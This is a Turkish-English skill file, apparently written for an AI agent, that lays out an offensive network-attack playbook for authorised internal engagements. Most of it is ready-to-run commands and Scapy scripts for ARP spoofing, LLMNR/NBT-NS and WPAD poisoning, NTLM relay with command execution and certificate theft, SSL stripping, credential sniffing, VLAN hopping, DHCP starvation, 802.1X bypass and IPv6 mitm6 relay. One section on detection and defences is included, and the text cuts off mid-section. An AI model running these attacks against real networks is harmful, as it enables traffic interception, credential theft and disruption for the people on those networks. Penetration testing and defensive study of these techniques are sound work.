---
name: offensive-network-attacks
description: "ARP spoofing, LLMNR/NBT-NS/mDNS poisoning, DNS poisoning, MITM saldırıları, VLAN hopping, DHCP saldırıları, 802.1X/NAC bypass, IPv6 saldırılarını kapsayan yoğun açıklama. Araçlar: Bettercap, Responder, mitm6, Ettercap, Wireshark. MITRE T1557, T1040. İç ağ değerlendirmesi yaparken veya Katman 2/3 saldırı yüzeyi test edilirken kullan. | Birleştirilen tetikleyici: Network protocol attack playbook. Use when exploiting layer 2/3 protocols including ARP spoofing, LLMNR/NBT-NS/mDNS poisoning, WPAD abuse, D"
---

# Ağ Saldırıları (Katman 2/3) -- Ofansif Metodoloji

Yetkili bir iç ağ tatbikatı sırasında Katman 2/3 altyapısına saldırıyorsun. ARP, DHCP, yayın tabanlı ad çözümleme, VLAN trunking ve IPv6 oto yapılandırmasının hiçbiri kimlik doğrulamaz -- kurbanın trafiğini senden geçirmek, kimlik bilgilerini ele geçirmek ve ağ sınırlarını aşmak için bu güveni sömürürsün.

## Hızlı İş Akışı

1. Konumunu haritala -- VLAN, alt ağ, ağ geçidi, DNS, DHCP kirası, IPv6 durumu.
2. Ana bilgisayarları ve açık metin kimlik bilgilerini keşfetmek için tcpdump/Wireshark ile pasif snifle.
3. LLMNR/NBT-NS/mDNS sorgularını gözlemlemek için Responder'ı analiz modunda çalıştır.
4. NTLMv2 hash'leri yakalamak için Responder poisoning'i etkinleştir.
5. Yakalanan hash'leri, SMB imzalama olmayan konaklara karşı ntlmrelayx ile relay et.
6. Hedefli MITM ve kimlik bilgisi dinlemesi için ağ geçidine karşı ARP spoof yap.
7. VLAN sınırlarını DTP müzakeresi ve 802.1Q çifte etiketleme ile kapla.
8. DNS ele geçirme (takeover) ve NTLM relay için IPv6 oto yapılandırmayı mitm6 ile sömür.

---

## ARP Spoofing

ARP kimlik doğrulama içermez. Victimin önbelleğinde ağ geçidi IP'sini kendi MAC adresinle eşleştirmek için gratuitous ARP yanıtları yollarsın; böylece trafiği senden geçirirsin.

### Bettercap ARP Modülü

```bash
sudo bettercap -iface eth0
net.probe on                              # discover live hosts
net.show
set arp.spoof.targets 10.0.0.50          # single target
set arp.spoof.fullduplex true            # poison both victim and gateway
arp.spoof on
```

### arpspoof ve Ettercap

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i eth0 -t 10.0.0.50 10.0.0.1   # tell victim you are the gateway
arpspoof -i eth0 -t 10.0.0.1 10.0.0.50   # tell gateway you are the victim (second terminal)

# Ettercap alternative
sudo ettercap -T -M arp:remote /10.0.0.50// /10.0.0.1//
sudo ettercap -T -M arp:remote -F inject.ef /10.0.0.50// /10.0.0.1//  # with filter
```

### Scapy ile Gratuitous ARP

```python
from scapy.all import Ether, ARP, sendp
import time

pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
    op=2, psrc="10.0.0.1", hwsrc="aa:bb:cc:dd:ee:ff", pdst="10.0.0.50"
)
while True:
    sendp(pkt, iface="eth0", verbose=False)
    time.sleep(2)
```

### Statik ARP Kayıtlarını Aşmak

Statik kayıtlar standart poisoning'i engeller. Çözümler: ARP tablosunu taşırarak ana bilgisayarı dinamik çözümlemeye geri bırakmak; DHCP/DNS saldırılarıyla Katman 3'te yönlendirme yapmak; ya da statik kayıt bulunmayan bir segmentten VLAN hopping ile saldırmak.

---

## LLMNR / NBT-NS / mDNS Poisoning

DNS başarısız olduğunda Windows LLMNR (UDP 5355), NBT-NS (UDP 137) ve mDNS'e (UDP 5353) düşer. Bu yayın sorgularını kendi IP adresinle yanıtlarsın; kurban, sahte servislerine kimlik doğrulamaya zorlanır.

### Responder Kurulumu ve Hash Yakalama

```bash
sudo responder -I eth0 -A                    # analyze mode -- observe without poisoning
sudo responder -I eth0 -wrf                  # full poisoning: -w WPAD, -r NBT-NS, -f fingerprint
# Hashes land in /opt/Responder/logs/
hashcat -m 5600 hashes.txt wordlist.txt -r rules/best64.rule   # NTLMv2
hashcat -m 5500 hashes.txt wordlist.txt                        # NTLMv1 (weaker)
```

WPAD yüksek değerli bir vektördür: tarayıcılar `wpad.dat` dosyasını önce DNS, sonra LLMNR/NBT-NS üzerinden arar. `-w` bayrağı, Responder'ın tarayıcı trafiğinden NTLM kimlik doğrulamasını şeffafça yakalayan kötü niyetli bir WPAD yapılandırması sunmasını sağlar.

### Inveigh (Windows-Yerel)

Ele geçirilmiş bir Windows ana bilgisayarından, Linux araçlarını dosyaya düşürmeden poisoning yap:

```powershell
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -mDNS Y -HTTP Y -HTTPS Y -Proxy Y
Inveigh.exe -FileOutput Y -NBNS Y -mDNS Y -HTTP Y -LLMNR Y   # C# binary avoids PS logging
```

### ntlmrelayx ile NTLMv1/v2 Relay

Crack başarısız olursa, yakalanan kimlik doğrulamasını SMB imzalama olmayan hedeflere relay et. Önce Responder.conf içinde SMB ve HTTP'yi devre dışı bırak -- ntlmrelayx bu protokolleri kendisi yönetir.

```bash
nxc smb 10.0.0.0/24 --gen-relay-list no-signing.txt
impacket-ntlmrelayx -tf no-signing.txt -smb2support -c "whoami"           # command exec
impacket-ntlmrelayx -tf no-signing.txt -t ldap://10.0.0.10 \
  --escalate-user attacker --delegate-access                               # LDAP privesc
impacket-ntlmrelayx -t http://ca.corp.local/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController                          # ADCS ESC8
```

Kimlik doğrulamayı Responder poisoning, PetitPotam, PrinterBug veya DFSCoerce ile tetikle.

---

## DNS Poisoning

DNS saldırıları trafiği uygulama katmanında yönlendirir. Çözümleme yolunu kontrol ediyorsan Katman 2 komşuluğuna gerek yok.

### DHCP Seçenek 6 ile Sahte DNS Sunucusu

DHCP starvation sonrasında veya DHCP snooping olmayan bir ağda, DNS olarak kendi IP adresinle (seçenek 6) dnsmasq dağıt:

```bash
# /etc/dnsmasq-rogue.conf:
#   interface=eth0
#   dhcp-range=10.0.0.100,10.0.0.200,255.255.255.0,12h
#   dhcp-option=3,10.0.0.99    # gateway
#   dhcp-option=6,10.0.0.99    # DNS
#   address=/intranet.corp.local/10.0.0.99
#   server=8.8.8.8
sudo dnsmasq -C /etc/dnsmasq-rogue.conf -d
```

### Scapy ile DNS Önbellek Poisoning

```python
from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send
import random

# Flood spoofed responses -- must match in-flight query txid and src port
for txid in range(1, 65535):
    pkt = IP(dst="10.0.0.2", src="8.8.8.8") / \
          UDP(sport=53, dport=random.randint(1024, 65535)) / \
          DNS(id=txid, qr=1, aa=1, qd=DNSQR(qname="intranet.corp.local"),
              an=DNSRR(rrname="intranet.corp.local", rdata="10.0.0.99", ttl=86400))
    send(pkt, verbose=False)
```

Modern çözücüler kaynak portları ve işlem kimliklerini (transaction ID) rastgeleleştirir. Pratik Kaminsky tarzı poisoning, her iki alanın da eşzamanlı eşleşmesini gerektirir.

### DNS Rebinding

Bir DNS kaydını sunucunla iç IP arasında çevirerek aynı-köken (same-origin) politikasını aş:

```bash
# singularity framework: first resolution serves JS payload, second returns internal target
./singularity -DNSRebindStrategy DNSRebindFromRequest \
  -ResponseIPAddr 10.0.0.99 -ResponseReboundIPAddr 192.168.1.1
```

---

## Adam Ortada (MITM)

Kurban ile ağ geçidi arasına yerleştikten sonra (ARP spoof, DHCP yönlendirmesi veya tap ile), trafiği dinle ve değiştir.

### Bettercap HTTP Proxy ve SSL Strip

```bash
sudo bettercap -iface eth0
set arp.spoof.targets 10.0.0.50
set arp.spoof.fullduplex true
arp.spoof on
set http.proxy.sslstrip true
http.proxy on
set net.sniff.verbose true
set net.sniff.regexp .*pass.*|.*user.*|.*login.*
net.sniff on
```

### sslstrip+ ve dns2proxy ile HSTS Bypass

sslstrip+ alan adlarını yeniden yazar (örneğin `accounts.google.com` → `accountss.google.com`), böylece tarayıcı HSTS uygulamaz. dns2proxy, yeniden yazılan alan adlarını gerçek IP adreslerine çözer.

```bash
arpspoof -i eth0 -t 10.0.0.50 10.0.0.1                                      # terminal 1
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 10000  # terminal 2
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 10000
python dns2proxy.py -i eth0                                                   # terminal 3
python sslstrip.py -l 10000 -a -w sslstrip.log                               # terminal 4
```

### Proxy Edilen Trafiğinden Kimlik Bilgisi Ele Geçirme

```bash
tshark -r capture.pcap -Y "http.authbasic" -T fields -e http.authbasic
tshark -r capture.pcap -Y "ftp.request.command == USER || ftp.request.command == PASS" \
  -T fields -e ftp.request.command -e ftp.request.arg
python3 Pcredz -f capture.pcap           # automated extraction (NTLM, HTTP, FTP, SMTP, SNMP)
sudo python3 net-creds.py -i eth0        # real-time credential sniffer
```

---

## VLAN Hopping

### Switch Spoofing (DTP Müzakeresi)

Switch portu dynamic auto/desirable modundaysa (yaygın Cisco varsayılanı), bir trunk müzakere et:

```bash
sudo yersinia dtp -attack 1 -interface eth0    # DTP trunk negotiation
sudo tcpdump -i eth0 -nn -e vlan              # verify trunk formed
sudo modprobe 8021q
sudo vconfig add eth0 100                      # sub-interface for VLAN 100
sudo ifconfig eth0.100 10.100.0.99 netmask 255.255.255.0 up
```

### Çifte Etiketleme (802.1Q)

Native VLAN'dayken ve switch yalnızca dış etiketi sıyırırken çalışır. Tek yönlüdür -- hedef VLAN'a gönderi yaparsın ama yanıtlar normal yoldan rotalanır ve sana ulaşmaz.

```python
from scapy.all import Ether, Dot1Q, IP, ICMP, ARP, sendp

# Outer tag = native VLAN (1), inner tag = target VLAN (100)
pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / \
      Dot1Q(vlan=1) / Dot1Q(vlan=100) / IP(dst="10.100.0.50") / ICMP()
sendp(pkt, iface="eth0")

# Double-tagged ARP poisoning into target VLAN
arp_poison = Ether(dst="ff:ff:ff:ff:ff:ff") / Dot1Q(vlan=1) / Dot1Q(vlan=100) / \
    ARP(op=2, psrc="10.100.0.1", hwsrc="aa:bb:cc:dd:ee:ff", pdst="10.100.0.50")
sendp(arp_poison, iface="eth0", count=10, inter=2)
```

### Yersinia Katman 2 Saldırıları

```bash
sudo yersinia stp -attack 4 -interface eth0  # STP root bridge takeover
sudo yersinia cdp -attack 1 -interface eth0  # CDP flood (Cisco switches)
```

---

## DHCP Saldırıları

### DHCP Starvation

Havuzu tüket; böylece meşru istemciler adres alamaz:

```bash
sudo dhcpstarv -i eth0                         # dedicated starvation tool
sudo yersinia dhcp -attack 1 -interface eth0   # Yersinia alternative
```

```python
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, RandMAC, sendp
import random

for i in range(500):
    mac = str(RandMAC())
    pkt = Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") / IP(src="0.0.0.0", dst="255.255.255.255") / \
          UDP(sport=68, dport=67) / BOOTP(chaddr=bytes.fromhex(mac.replace(":", "")),
          xid=random.randint(1, 0xFFFFFFFF)) / DHCP(options=[("message-type", "discover"), "end"])
    sendp(pkt, iface="eth0", verbose=False)
```

### Ağ Geçidi Yönlendirmesi için Sahte DHCP Sunucusu

Starvation sonrasında, kendi IP adresini ağ geçidi ve DNS olarak sunan kiralamalar ver:

```bash
# /etc/dnsmasq-rogue.conf: interface=eth0, dhcp-range=10.0.0.100,10.0.0.200,255.255.255.0,12h
#   dhcp-option=3,10.0.0.99 (gateway)   dhcp-option=6,10.0.0.99 (DNS)   dhcp-authoritative
sudo dnsmasq -C /etc/dnsmasq-rogue.conf -d
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

---

## 802.1X / NAC Bypass

### MAB Bypass (MAC Spoofing)

NAC, yazıcılar/VoIP telefonları için MAC Authentication Bypass kullanıyorsa, yetkilendirilmiş bir MAC spoof et:

```bash
sudo tcpdump -i eth0 -e -c 100 | awk '{print $2}' | sort -u  # discover authorized MACs
sudo ip link set eth0 down
sudo ip link set eth0 address AA:BB:CC:DD:EE:FF
sudo ip link set eth0 up && sudo dhclient eth0
```

### Hub / Köprü Ekleme

Kimliği doğrulanmış bir cihaz ile switch portu arasında köprü kur. 802.1X portu doğrular, tek tek MAC adreslerini değil -- trafiğin, kimliği doğrulanmış oturumu paylaşır:

```bash
sudo ip link add name br0 type bridge
sudo ip link set eth0 master br0          # eth0 to switch
sudo ip link set eth1 master br0          # eth1 to authenticated device
sudo ip link set br0 up
```

### Sertifika Taklidi

EAP-TLS kullanılıyorsa ve RADIUS sunucusu CA zincirini sıkı şekilde doğrulamıyorsa:

```bash
openssl req -new -x509 -days 365 -keyout fake-ca.key -out fake-ca.crt -subj "/CN=Corp-CA/O=Corp"
openssl req -new -keyout client.key -out client.csr -subj "/CN=PRINTER01/O=Corp"
openssl x509 -req -in client.csr -CA fake-ca.crt -CAkey fake-ca.key -CAcreateserial -out client.crt
# wpa_supplicant config: key_mgmt=IEEE8021X, eap=TLS, identity="PRINTER01", certs as above
sudo wpa_supplicant -i eth0 -D wired -c /etc/wpa_supplicant/wired.conf
```

### NAC Profiling'i Aşma

Beklenen cihaz parmak izini eşleştir -- OUI, DHCP hostname, TCP yığını:

```bash
sudo macchanger -m 00:1A:4B:XX:XX:XX eth0                     # HP printer OUI
sudo dhclient -H "HP-LaserJet-M402" eth0                       # expected hostname
sudo iptables -t mangle -A POSTROUTING -j TTL --ttl-set 128   # Windows TTL
```

---

## IPv6 Saldırıları

İç ağların çoğu çift yığın (dual-stack) çalıştırır ama IPv6 izlemez. Windows, IPv4 yerine IPv6 DNS'i tercih eder -- bir IPv6 DNS sunucusu duyur (advertise), böylece tüm sorgular senden geçsin.

### mitm6 ile SLAAC Kötüye Kullanımı

mitm6 DHCPv6 isteklerine yanıt verir, ana bilgisayarını DNS olarak atar; ardından kurbanların ad çözümleme aramaları, relay dinleyicine NTLM kimlik doğrulaması geri döndürür:

```bash
sudo mitm6 -d corp.local -i eth0                                       # terminal 1: DNS takeover
impacket-ntlmrelayx -6 -t ldaps://dc01.corp.local \
  --delegate-access -wh attacker-wpad.corp.local                        # terminal 2: relay
```

### Router Advertisement Spoofing

```python
from scapy.all import (Ether, IPv6, ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr,
                        ICMPv6NDOptPrefixInfo, ICMPv6NDOptRDNSS, sendp)

ra = Ether(dst="33:33:00:00:00:01") / IPv6(dst="ff02::1") / \
     ICMPv6ND_RA(routerlifetime=1800) / ICMPv6NDOptSrcLLAddr(lladdr="aa:bb:cc:dd:ee:ff") / \
     ICMPv6NDOptPrefixInfo(prefix="fd00::", prefixlen=64, validlifetime=1800) / \
     ICMPv6NDOptRDNSS(dns=["fd00::99"], lifetime=1800)
sendp(ra, iface="eth0", loop=1, inter=5)
```

### DHCPv6 Poisoning ve THC-IPV6

```bash
sudo atk6-fake_dhcps6 eth0 fd00::99 fe80::1 corp.local   # fake DHCPv6 server
sudo atk6-alive6 eth0                                      # discover IPv6 hosts
sudo atk6-fake_router6 eth0 fd00::/64                      # SLAAC prefix injection
sudo atk6-parasite6 eth0                                   # ICMPv6 neighbor spoofing
sudo atk6-flood_router6 eth0                                # RA flood (DoS)
```

### IPv6 Üzerinden NTLM Relay

```bash
sudo mitm6 -d corp.local -i eth0 --ignore-nofqdn
impacket-ntlmrelayx -6 -t http://ca.corp.local/certsrv/certfnsh.asp \
  -smb2support --adcs --template Machine                    # relay to ADCS for cert theft
```

---

## Sniffing ve Trafik Analizi

Pasif sniffing sıfır gürültü üretir. Aktif her teknikten önce buradan başla.

### tcpdump

```bash
sudo tcpdump -i eth0 -w capture.pcap -nn                                         # full capture
sudo tcpdump -i eth0 -w auth.pcap -nn 'port 21 or port 23 or port 25 or port 445 or port 80'
sudo tcpdump -i eth0 -w broadcast.pcap -nn 'udp port 5355 or udp port 137 or udp port 5353'
sudo tcpdump -i eth0 -w dhcp.pcap -nn 'udp port 67 or udp port 68'
```

### Wireshark Görüntüleme Filtreleri

```text
http.authbasic                          HTTP Basic Auth
ftp.request.command == "PASS"           FTP password
smtp.req.parameter contains "AUTH"      SMTP auth
ntlmssp                                 NTLM SSP traffic
ntlmssp.auth.username                   NTLM username
smb2.cmd == 1                           SMB session setup
dns.qry.name contains "wpad"            WPAD queries
llmnr                                   LLMNR broadcast
arp.duplicate-address-detected          ARP anomalies
vlan                                    802.1Q frames
snmp.community                          SNMP strings
kerberos.msg.type == 10                 Kerberos AS-REQ
```

### Kimlik Bilgisi Çıkarımı

```bash
python3 Pcredz -f capture.pcap                                                    # from pcap
sudo python2 net-creds.py -i eth0                                                 # real-time
tshark -r capture.pcap -Y "http.request.method == POST" \
  -T fields -e http.host -e http.request.uri -e urlencoded-form.value             # HTTP POST
```

---

## Tespit / Savunmacı Görüşü

| Saldırı | Birincil Tespit | Önemli Göstergeler |
|--------|------------------|----------------|
| ARP Spoofing | Ağ geçidi IP'si için tekrar MAC, ARP fırtınası | DAI logları, IDS ARP anomali imzaları |
| LLMNR/NBT-NS Poisoning | Beklenmeyen multicast yanıtları, bilinmeyen konaklara SMB kimlik doğrulaması | Olay 4697, ağ IDS, LLMNR trafik şişkinlikleri |
| DNS Poisoning | Uyuşmayan DNS yanıtları, TTL anomalileri | DNS sorgu logları, RPZ alarmları, DNSSEC doğrulama başarısızlıkları |
| MITM / SSL Strip | Yalnızca-HTTPS bilinen servislerde HTTP, sertifika uyarıları | HSTS preload başarısızlıkları, proxy logları, certificate transparency |
| VLAN Hopping | Access portlardan gelen DTP çerçeveleri, çift etiketli çerçeveler | Switch port güvenlik logları, beklenmeyen 802.1Q çerçeveleri |
| DHCP Starvation | Rastgele MAC adreslerinden hızlı DHCP discover fırtınası | DHCP snooping ihlalleri, alışılmadık OUI desenleri |
| Sahte DHCP | Çok sayıda DHCP offer, çakışan ağ geçidi/DNS | DHCP snooping güvenilir port ihlalleri |
| 802.1X Bypass | MAC dalgalanması (flapping), doğrulanmış portta çoklu MAC | Port güvenlik ihlalleri, 802.1X yeniden kimlik doğrulama başarısızlıkları |
| IPv6 SLAAC/DHCPv6 | Beklenmeyen RA'lar, bilinmeyen kaynaktan DHCPv6 | RA Guard ihlalleri, NDPMon alarmları |
| Pasif Sniffing | Promiscuous NIC modu | Promiscuous tespit betikleri, switch SPAN alarmları |

Karşılaşacağın savunmacı kontrolleri:

- **Dynamic ARP Inspection (DAI)** -- ARP'yi DHCP snooping tablosuna karşı doğrular; ARP spoofing'i engeller.
- **DHCP Snooping** -- DHCP'yi güvenilir portlara kısıtlar; sahte DHCP ve starvation'ı engeller.
- **Port Security** -- port başına MAC sayısını sınırlar; starvation ve MAB spoofing'i engeller.
- **RA Guard** -- yetkisiz Router Advertisement'ları süzer; mitm6/SLAAC'i engeller.
- **SMB İmzalama / LDAP İmzalama+Kanal Bağlama** -- NTLM relay'i engeller.
- **Native VLAN sertleştirme** (native VLAN olarak kullanılmayan VLAN) -- çifte etiketlemeyi geçersiz kılar.
- **Private VLAN'lar** -- aynı VLAN içinde host-to-host trafiğini engeller; ARP spoof kapsamını daraltır.
- **NDR** (Darktrace, Vectra, ExtraHop) -- anomali yan (lateral) trafiğini tespit eder.

---

## Tatbikat Cheatsheet

```text
SCENARIO                              TECHNIQUE                    TOOL / COMMAND
------------------------------------  ---------------------------  ------------------------------------------------
Harvest creds passively               LLMNR/NBT-NS poisoning      responder -I eth0 -wrf
Creds captured, won't crack           NTLM relay                  ntlmrelayx -tf targets.txt -smb2support
MITM a specific host                  ARP spoof + sniff           bettercap: arp.spoof on + net.sniff on
Intercept HTTPS traffic               SSL strip + HSTS bypass     sslstrip+ / dns2proxy / bettercap http.proxy
Reach another VLAN                    DTP trunk negotiation       yersinia dtp -attack 1
Reach VLAN (DTP disabled)             Double tagging              scapy: Dot1Q(vlan=1)/Dot1Q(vlan=target)
Exhaust DHCP, become gateway          Starvation + rogue DHCP     dhcpstarv + dnsmasq rogue config
Bypass 802.1X (MAB fallback)          MAC spoofing                macchanger -m <auth_mac> eth0
Bypass 802.1X (physical)              Bridge insertion             ip link add br0 type bridge
IPv6 DNS takeover + relay             SLAAC/DHCPv6 poisoning      mitm6 -d domain + ntlmrelayx -6
Passive recon only                    Traffic sniffing             tcpdump -i eth0 -w capture.pcap
Extract creds from capture            Credential extraction        PCredz -f capture.pcap / net-creds
Disrupt STP topology                  STP root bridge attack       yersinia stp -attack 4
Poison from Windows foothold          Windows-native poisoning     Inveigh -LLMNR Y -NBNS Y
```

MITRE ATT&CK başvuruları:

- T1557 -- Adam Ortada (Adversary-in-the-Middle)
- T1557.001 -- LLMNR/NBT-NS Poisoning ve SMB Relay
- T1557.002 -- ARP Önbellek Poisoning
- T1557.003 -- DHCP Spoofing
- T1040 -- Ağ Sniffing
- T1599 -- Ağ Sınırı Köprüleme

---

## Temel Kaynaklar

- Bettercap documentation: https://www.bettercap.org/modules/
- Responder: https://github.com/lgandx/Responder
- mitm6: https://github.com/dirkjanm/mitm6
- Impacket (ntlmrelayx): https://github.com/fortra/impacket
- Ettercap: https://www.ettercap-project.org/
- Yersinia: https://github.com/tomac/yersinia
- THC-IPV6: https://github.com/vanhauser-thc/thc-ipv6
- Inveigh: https://github.com/Kevin-Robertson/Inveigh
- Scapy: https://scapy.readthedocs.io/
- PCredz: https://github.com/lgandx/PCredz
- Singularity (DNS rebinding): https://github.com/nccgroup/singularity
- The Hacker Recipes -- NTLM relay: https://www.thehacker.recipes/ad/movement/ntlm/relay
- MITRE ATT&CK T1557: https://attack.mitre.org/techniques/T1557/
- MITRE ATT&CK T1040: https://attack.mitre.org/techniques/T1040/

## Birleştirilen kaynak: `network-protocol-attacks`
> Önceki B/C becerisinden korunan benzersiz talimatlar ve tetikleyiciler.

# SKILL: Network Protocol Attacks — Expert Attack Playbook
## 0. RELATED ROUTING
Before going deep, consider loading:
- [tunneling-and-pivoting](../tunneling-and-pivoting/SKILL.md) after establishing MitM position for traffic redirection
- [ntlm-relay-coercion](../ntlm-relay-coercion/SKILL.md) for relaying captured NTLM hashes from poisoning attacks
- [unauthorized-access-common-services](../unauthorized-access-common-services/SKILL.md) for exploiting services discovered during network attacks
- [traffic-analysis-pcap](../traffic-analysis-pcap/SKILL.md) for analyzing captured traffic from MitM
### Advanced Reference
Also load [NAME_RESOLUTION_POISONING.md](./NAME_RESOLUTION_POISONING.md) when you need:
- Detailed Responder/mitm6 configuration and workflows
- NTLM relay target selection and chaining
- Credential format analysis and cracking priorities
## 1. ARP SPOOFING
### Gratuitous ARP — MitM Positioning
# arpspoof (dsniff suite)
arpspoof -i eth0 -t VICTIM_IP GATEWAY_IP &
arpspoof -i eth0 -t GATEWAY_IP VICTIM_IP &
# ettercap — ARP poisoning with sniffing
ettercap -T -q -i eth0 -M arp:remote /VICTIM_IP// /GATEWAY_IP//
# bettercap — modern framework
bettercap -iface eth0
> set arp.spoof.targets VICTIM_IP
> arp.spoof on
> net.sniff on
### Selective Targeting
# bettercap — target specific hosts, avoid detection
> set arp.spoof.targets 10.0.0.50,10.0.0.51
> set arp.spoof.internal true
### Detection Indicators
- Duplicate MAC addresses in ARP table
- Gratuitous ARP storms from non-gateway IPs
- Tools: `arpwatch`, static ARP entries, 802.1X port authentication
## 2. LLMNR / NBT-NS / mDNS POISONING
### Responder — Credential Capture
# Basic poisoning (LLMNR + NBT-NS + mDNS)
responder -I eth0 -dwPv
# Key flags:
# -d  Enable answers for DHCP broadcast requests (fingerprinting)
# -w  Start WPAD rogue proxy
# -P  Force NTLM auth for WPAD
# -v  Verbose
# Analyze mode only (passive, no poisoning)
responder -I eth0 -A
### Captured Hash Formats
| Protocol | Hash Type | Hashcat Mode | Crackability |
|---|---|---|---|
| NTLMv1 | NetNTLMv1 | 5500 | Fast — rainbow tables viable |
| NTLMv2 | NetNTLMv2 | 5600 | Moderate — dictionary + rules |
| NTLMv1-ESS | NetNTLMv1 | 5500 | Fast — same as NTLMv1 |
# Crack captured hashes
